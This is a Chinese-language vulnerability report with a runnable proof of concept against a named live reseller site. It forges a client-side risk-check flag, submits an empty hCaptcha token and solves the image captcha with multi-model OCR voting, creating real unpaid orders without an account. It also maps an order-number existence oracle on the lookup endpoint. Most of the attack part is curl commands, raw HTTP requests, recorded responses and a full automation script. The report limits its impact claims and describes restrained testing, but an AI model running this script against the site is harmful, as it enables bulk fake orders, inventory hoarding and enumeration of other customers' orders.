# hwaitool.net 建单风控标记客户端可伪造 + /orders/lookup 零凭证订单号存在性 oracle

## 一、适用面与原理

自研代充站用 Next.js App Router **Server Action** 做下单提交（`/checkout/<slug>` 页面内 `<input type="hidden">` 携带 `$ACTION_1:0` / `$ACTION_1:1` / `$ACTION_KEY`）。它的"人机验证 + 风控"两层全部落在客户端：

1. **hCaptcha 从未参与校验**：`hcaptcha_token` 提交空串，服务端照单收下，不向上游做 siteverify，也不因空 token 拒绝。同站 `/api/checkout/order-risk` 对 gmail/qq/163/outlook 恒返回 `{"blocked":false,"captchaRequired":false}`，前端根本不会渲染 hCaptcha 分支。
2. **`order_risk_checked` 是纯标记位**：前端调过 order-risk 后把它置 `1`，服务端无条件信任该字段——客户端直接写 `1` 等于"自证已过风控"。反向对照：该字段留空 → `303 /checkout/<slug>?error=request_failed`，说明服务端**只检查字段有没有值，不检查值从哪来**。
3. 于是唯一真实门槛只剩 **5 位图形码**（320x112 PNG，字符集约 31 个、大小写敏感），`ddddocr` 多模型 + 多预处理七路投票可稳定识别。

结果：零账号、零支付，每轮 3 个请求即可落一张真实未付订单，可脚本化批量占用订单库与库存。

配套侧路 `/orders/lookup`：无验证码、无 hCaptcha、无会话，但对"真实订单号"与"虚构订单号"的响应码/跳转分叉，构成**零凭证订单号存在性 oracle**。注意：**无凭证读单本身不成立**——只拿到订单号会被 order_access 拦，必须订单号 + 正确查询密码才 200 读到明细。

## 二、前置条件

- 目标公网可达。`curl` 必须 `--noproxy '*'` 直连；走记录/企业代理会出现 TLS EOF 或响应改写，是本族最常见的"全阴性"假象来源。
- 零账号：`agentDomainMode=1` 走游客建单。
- `customerEmail` 用域白名单内邮箱（gmail 实测放行）；`lookupPassword` ≥6 位。
- `pip install ddddocr`（1.6.1 实测）。
- **每次提交前必须重新取图**：挑战 Cookie 一次性（成功后 `Max-Age=0`），且有 180s TTL。
- **每次请求前必须现取 `$ACTION_*`**：action id 随构建轮换，勿抄死值。
- 串行，间隔 1.5–1.8s（实测无 429；仍建议保守）。

## 三、复现步骤

### 3.0 取下单契约（页面 hidden input）

```bash
H=https://hwaitool.net
SLUG=chatgpt-plus-two
curl -sk --noproxy '*' -c jar.txt -b jar.txt "$H/checkout/$SLUG" -o page.html
grep -oE 'name="\$(ACTION[^"]*)"[^>]*' page.html
```

实测值形态（**每次都要重取**）：

```text
$ACTION_REF_1 = ""                                                                # 空串是正常的
$ACTION_1:0   = {"id":"7858f49ececce7d70c4f3f0fad919770b52eca749c","bound":"$@1"} # 40 hex，随构建轮换
$ACTION_1:1   = ["chatgpt-plus-two","hw",{"captchaError":"","captchaRefreshKey":0,"hcaptchaRefreshKey":0}]
$ACTION_KEY   = k235a2029658d9630bd4c210871ae4685                                  # 32 hex
```

### 3.1 两步取图（缺一步拿不到图）

```bash
CLOCK=$(openssl rand -hex 18)                       # 必须 36 hex
T=$(curl -sk --noproxy '*' -I "$H/api/auth/captcha?purpose=checkout&clock=$CLOCK" \
      | grep -i x-captcha-server-time | tr -dc '0-9')   # 13 位毫秒，服务端时钟，不能本地猜
curl -sk --noproxy '*' -b jar.txt -c jar.txt -D cap.hdr \
  -H "Referer: $H/checkout/$SLUG" \
  "$H/api/auth/captcha?purpose=checkout&id=${T}_${CLOCK}" -o cap.png
```

判据：`HTTP/2 200` + `content-type: image/png` + 320x112 / 约 17KB + `set-cookie: bebei_captcha_checkout_<sig>=<JWT>`（Max-Age=180）。

### 3.2 OCR（七路投票）

```bash
python3 - < cap.png
# ddddocr.DdddOcr(show_ad=False) 默认模型 + old=True 模型 + x2 放大 / inv 反色 / bw 二值化 / x3 放大
# 实测首轮七路全部输出同一答案（j4w7g），votes=7，零分歧
```

取图/OCR 的完整细节与字符集边界见同源条目 `hwaitool.net-api-auth-captcha-两步取图协议-5-位-png-ddddocr-4-4`（kb#27864），本条只复述到能跑通。

### 3.3 核心请求：伪造风控标记 + 空 hCaptcha

```http
POST /checkout/chatgpt-plus-two HTTP/2
Host: hwaitool.net
Origin: https://hwaitool.net
Referer: https://hwaitool.net/checkout/chatgpt-plus-two
Content-Type: multipart/form-data

$ACTION_REF_1=
$ACTION_1:0={"id":"7858f49ececce7d70c4f3f0fad919770b52eca749c","bound":"$@1"}
$ACTION_1:1=["chatgpt-plus-two","hw",{"captchaError":"","captchaRefreshKey":0,"hcaptchaRefreshKey":0}]
$ACTION_KEY=k235a2029658d9630bd4c210871ae4685
agentDomainMode=1
customerEmail=<probe>@gmail.com
lookupPassword=<>=6位口令>
quantity=1
captcha=j4w7g
selectedPaymentOptionId=ownepay:alipay-lin
selectedPaymentIntent=online
hcaptcha_token=                  ← 空
order_risk_checked=1             ← 客户端自填的"已过风控"
paymentOptionId=ownepay:alipay-lin
```

curl 形态（`$` 开头的字段名用 `--form-string`，避免文件名/`@` 语义）：

```bash
curl -sk --noproxy '*' -b jar.txt -c jar.txt -D post.hdr -o /dev/null \
  -w '%{http_code} %{redirect_url}\n' -X POST "$H/checkout/$SLUG" \
  -H "Origin: $H" -H "Referer: $H/checkout/$SLUG" \
  --form-string '$ACTION_REF_1=' \
  --form-string '$ACTION_1:0={"id":"<40hex>","bound":"$@1"}' \
  --form-string '$ACTION_1:1=["'"$SLUG"'","hw",{"captchaError":"","captchaRefreshKey":0,"hcaptchaRefreshKey":0}]' \
  --form-string '$ACTION_KEY=<32hex>' \
  --form-string 'agentDomainMode=1' \
  --form-string 'customerEmail=<probe>@gmail.com' \
  --form-string 'lookupPassword=<>=6位口令>' \
  --form-string 'quantity=1' \
  --form-string 'captcha=<5位码>' \
  --form-string 'selectedPaymentOptionId=ownepay:alipay-lin' \
  --form-string 'selectedPaymentIntent=online' \
  --form-string 'hcaptcha_token=' \
  --form-string 'order_risk_checked=1' \
  --form-string 'paymentOptionId=ownepay:alipay-lin'
```

**命中响应**：

```http
HTTP/2 303
location: /orders/HW2026111205170247C2BFAD/payment?autopay=ownepay%3Aalipay-lin&created=1&key=<REDACTED>
set-cookie: bebei_order_access_v4_fd1243b62e955565=<REDACTED>; Path=/; Max-Age=7200; Secure; HttpOnly; SameSite=lax
set-cookie: bebei_captcha_checkout_a_hCgV_VRkD1czYXinmPdl=; Path=/; Max-Age=0   ← 挑战一次性消费
```

跟随 `location` 拿支付页：`HTTP/2 200` / 48675B，单价 ¥165.00 + 4% 手续费 ¥6.60 = 应付 ¥171.60，订单状态「待处理」，付款时限 30 分钟。**全程未支付 ⇒ 真实落库**。

### 3.4 判据与对照矩阵

| 变量 | 结果 | 结论 |
|---|---|---|
| `order_risk_checked=1` + `hcaptcha_token=` 空 | 303 → `/orders/<no>/payment?...&created=1&key=...` | **命中**：风控层形同虚设，真实落单 |
| `order_risk_checked=`（留空） | 303 → `/checkout/<slug>?error=request_failed` | 服务端只判"有无值"，不判来源 |
| `quantity=0` / `-1` / `9999` / `abc` | 303 → `/checkout/<slug>?error=checkout_5e6b26ce45` | 数量有服务端校验 |
| `quantity=01`（前导零） | 303 → `/orders/<no>/payment?...` | 数量归一化过宽，仍落单 |
| `captcha` 错/过期 | 提交后回到 `?error=request_failed` 或页面报图形码错误 | 唯一真实门槛是图形码 |

### 3.5 侧路：`/orders/lookup` 六态（无验证码、无 hCaptcha）

```bash
AID=401467acbc0be6cbacb6b656f4896afa21ae4834f4     # 随构建轮换，从 /orders/lookup 页面 hidden input 现取
curl -sk --noproxy '*' -D - -o /dev/null -X POST "$H/orders/lookup" \
  -H "Origin: $H" -H "Referer: $H/orders/lookup" \
  --form-string "\$ACTION_ID_$AID=" \
  --form-string 'agentCode=hw' --form-string 'agentDomainMode=1' \
  --form-string 'search=<订单号或邮箱>' --form-string 'secret=<查询密码|空>'
```

| 态 | 输入 | 响应 |
|---|---|---|
| A | 正确订单号 + 正确密码 | `303 /orders/<no>` → 跟随 `GET 200` / 38206B，含订单号、¥165.00、待处理、下单邮箱 |
| B | 正确订单号 + 错密码 | `303 /orders/lookup?notice=lookup_secret_invalid` |
| C | 仅订单号（secret 空） | `303 /orders/<no>` → `GET 307 → /orders/lookup?notice=order_access_required`（无明细） |
| D | 仅邮箱 | `303 /orders/lookup?notice=lookup_secret_required` |
| E | 邮箱 + 错密码 | `303 /orders/lookup?notice=lookup_invalid_credentials`（通用文案） |
| F | 虚构号（格式合法，如 `HW20260101000000AAAAAAAA`） | `303 /orders/<fake>` → `GET 404` |

两处 oracle：

1. **307 `order_access_required` vs 404** ⇒ 零凭证判定"这个订单号在不在库里"。
2. **B 的 `lookup_secret_invalid` vs E 的 `lookup_invalid_credentials`** ⇒ 文案分叉，同样可判订单号存在性（邮箱维度则被泛化保护）。

订单号格式：`HW` + `YYYYMMDD`(8) + `HHmmss`(6) + `8位大写hex`，共 24 字符。

## 四、参考脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""hwaitool.net 建单风控标记伪造 PoC
核心：hcaptcha_token 留空 + order_risk_checked=1（客户端自填）→ 服务端零拦截落单
唯一真实门槛是 5 位图形码（ddddocr 多模型投票）
用法: python3 poc.py --slug chatgpt-plus-two --email <自选@gmail.com> --password <>=6位>
"""
import os, re, sys, json, html, time, secrets, argparse, subprocess

UA = os.environ.get("ARTEX_UA",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
BASE = "https://hwaitool.net"
WORK = os.path.dirname(os.path.abspath(__file__))
CHARSET = set("2346789ABCDEFGHJKMNPQRSTUVWXYZabcdefghjkmnpqrstuvwxyz")


def curl(args, timeout=45):
    p = subprocess.run(["curl", "-sk", "--noproxy", "*", "-m", str(timeout), "-A", UA] + args,
                       capture_output=True, text=True)
    return p.stdout


def hidden(body, name):
    m = re.search(r'<input[^>]*name="%s"[^>]*>' % re.escape(name), body)
    if not m:
        return None
    v = re.search(r'value="([^"]*)"', m.group(0))
    return html.unescape(v.group(1)) if v else ""


def fetch_captcha(jar, purpose="checkout", slug="chatgpt-plus-two"):
    clock = secrets.token_hex(18)                     # 36 hex
    h = curl(["-I", f"{BASE}/api/auth/captcha?purpose={purpose}&clock={clock}"], 30)
    m = re.search(r"x-captcha-server-time:\s*(\d{13})", h, re.I)
    if not m:
        time.sleep(1.2)
        h = curl(["-I", f"{BASE}/api/auth/captcha?purpose={purpose}&clock={clock}"], 30)
        m = re.search(r"x-captcha-server-time:\s*(\d{13})", h, re.I)
    if not m:
        return None
    img = os.path.join(WORK, "cap.png")
    curl(["-b", jar, "-c", jar, "-D", img + ".hdr", "-o", img,
          "-H", f"Referer: {BASE}/checkout/{slug}",
          f"{BASE}/api/auth/captcha?purpose={purpose}&id={m.group(1)}_{clock}"], 30)
    hd = open(img + ".hdr", encoding="utf-8", errors="replace").read()
    if not os.path.exists(img) or os.path.getsize(img) < 2000 or " 200" not in hd.splitlines()[0]:
        return None
    return img


def ocr_vote(path):
    """七路投票：default/old/beta + x2/inv/bw/x3；只留长度 5 且全在字符集内的候选"""
    import ddddocr
    from PIL import Image, ImageOps
    raw = open(path, "rb").read()
    votes = []
    for kw in ({}, {"old": True}):
        try:
            votes.append(ddddocr.DdddOcr(show_ad=False, **kw).classification(raw))
        except Exception:
            pass
    try:
        votes.append(ddddocr.DdddOcr(show_ad=False, beta=True).classification(raw))
    except Exception:
        pass
    im = Image.open(path).convert("RGB")
    g = ImageOps.grayscale(im)
    variants = {
        "x2": im.resize((im.width * 2, im.height * 2), Image.LANCZOS),
        "inv": ImageOps.invert(g).convert("RGB"),
        "bw": g.point(lambda p: 0 if p < 128 else 255).convert("RGB"),
        "x3": im.resize((im.width * 3, im.height * 3), Image.LANCZOS),
    }
    d = ddddocr.DdddOcr(show_ad=False)
    for k, v in variants.items():
        p2 = os.path.join(WORK, f"cap_{k}.png")
        v.save(p2)
        try:
            votes.append(d.classification(open(p2, "rb").read()))
        except Exception:
            pass
    clean = [c for c in votes if c and len(c) == 5 and all(ch in CHARSET for ch in c)]
    if not clean:
        return None, votes
    return max(set(clean), key=clean.count), votes


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--slug", default="chatgpt-plus-two")
    ap.add_argument("--email", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--pay", default="ownepay:alipay-lin")
    ap.add_argument("--qty", default="1")
    a = ap.parse_args()

    jar = os.path.join(WORK, "jar.txt")
    if os.path.exists(jar):
        os.remove(jar)

    page = curl(["-b", jar, "-c", jar, f"{BASE}/checkout/{a.slug}", "-o",
                 os.path.join(WORK, "page.html"), "-w", "%{http_code}"])
    body = open(os.path.join(WORK, "page.html"), encoding="utf-8", errors="replace").read()
    act = {n: hidden(body, n) for n in ("$ACTION_REF_1", "$ACTION_1:0", "$ACTION_1:1", "$ACTION_KEY")}
    if not act["$ACTION_1:0"] or not act["$ACTION_KEY"]:
        sys.exit("[-] 未取到 $ACTION_* —— 页面改版或被杀，重新抓 chunk")

    for attempt in range(1, 7):
        img = fetch_captcha(jar, "checkout", a.slug)
        if not img:
            print(f"[{attempt}] 取图失败，退避 2s")
            time.sleep(2)
            continue
        code, votes = ocr_vote(img)
        print(f"[{attempt}] votes={votes} picked={code}")
        if not code:
            time.sleep(1.6)
            continue
        out = curl([
            "-b", jar, "-c", jar, "-D", os.path.join(WORK, "post.hdr"),
            "-o", os.path.join(WORK, "post.html"),
            "-w", "%{http_code} %{redirect_url}",
            "-X", "POST", f"{BASE}/checkout/{a.slug}",
            "-H", f"Origin: {BASE}", "-H", f"Referer: {BASE}/checkout/{a.slug}",
            "--form-string", "$ACTION_REF_1=" + (act["$ACTION_REF_1"] or ""),
            "--form-string", "$ACTION_1:0=" + act["$ACTION_1:0"],
            "--form-string", "$ACTION_1:1=" + act["$ACTION_1:1"],
            "--form-string", "$ACTION_KEY=" + act["$ACTION_KEY"],
            "--form-string", "agentDomainMode=1",
            "--form-string", "customerEmail=" + a.email,
            "--form-string", "lookupPassword=" + a.password,
            "--form-string", "quantity=" + a.qty,
            "--form-string", "captcha=" + code,
            "--form-string", "selectedPaymentOptionId=" + a.pay,
            "--form-string", "selectedPaymentIntent=online",
            "--form-string", "hcaptcha_token=",          # ← 空
            "--form-string", "order_risk_checked=1",      # ← 客户端伪造
            "--form-string", "paymentOptionId=" + a.pay,
        ])
        print(f"[{attempt}] -> {out}")
        if re.search(r"/orders/[A-Z0-9]{16,}", out):
            print("[+] 落单成功（未支付）：", out)
            return
        time.sleep(1.8)
    sys.exit("[-] 6 轮未落单，检查 action 契约/OCR/Cookie jar")


if __name__ == "__main__":
    main()
```

## 五、失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部超时 / TLS 异常 / HTTP=000 | 走了本机 mitm 或企业代理；改 `curl --noproxy '*'` 直连（本族第一号假阴性来源） |
| `?error=request_failed` | `order_risk_checked` 没传或传空；或 `$ACTION_*` / 挑战 Cookie 过期、被复用 |
| `?error=checkout_5e6b26ce45` | `quantity` 非法（0/负数/超上限/非数字）；但前导零 `01` 仍可过 |
| 取图 400 `Captcha image unavailable` | 少带 `id=<time>_<clock>` 参数，或 `clock` 不是 36 hex，或 `T` 不是服务端时钟（不能本地时间戳顶替） |
| 取图 200 但 OCR 全空 | ddddocr 版本/预处理不足；用 default+old+beta 三模型 + x2/inv/bw/x3 投票，只留长度 5 且在字符集内的候选 |
| 提交后图形码报错 | 挑战 Cookie 一次性：同一张图不能提交两次，必须重取 |
| `$ACTION_KEY` 404/无 output | action id 随构建轮换，必须从当前页面 hidden input 现取，勿抄本条的值 |
| 查单总是 404 | 订单号格式不对：应为 `HW`+14 位数字+8 位大写 hex；或路由在多租户其它域 |

## 六、影响边界（不超卖）

- 已证实：hCaptcha 层不参与校验；`order_risk_checked` 可客户端伪造；零账号零支付可真实落单（订单号 + accessKey + 订单访问 Cookie 均服务端下发）；`/orders/lookup` 的 307-vs-404 与错密码文案分叉可作零凭证订单号存在性 oracle。
- **未证实**：无凭证读单（态 C 被 `order_access_required` 拦住，必须订单号 + 正确密码才 200）；金额篡改（单价/手续费/应付由服务端按 quantity 与费率重算，本轮未观察到客户端可影响）；订单状态机推进；支付/资金到账。
- 定位：这是**人机验证与风控闸门失效 + 零成本建单放大面**，属业务逻辑/校验控制类，不是资金损失或数据库突破。要升级成资金链结论必须另证"未支付订单被推进为已支付"或"兑换凭证被实际下发"。
- 作业纪律：只用自建最小额探针单，不支付、不读他人订单、不批量刷单；取图/提交间隔 1.5–1.8s。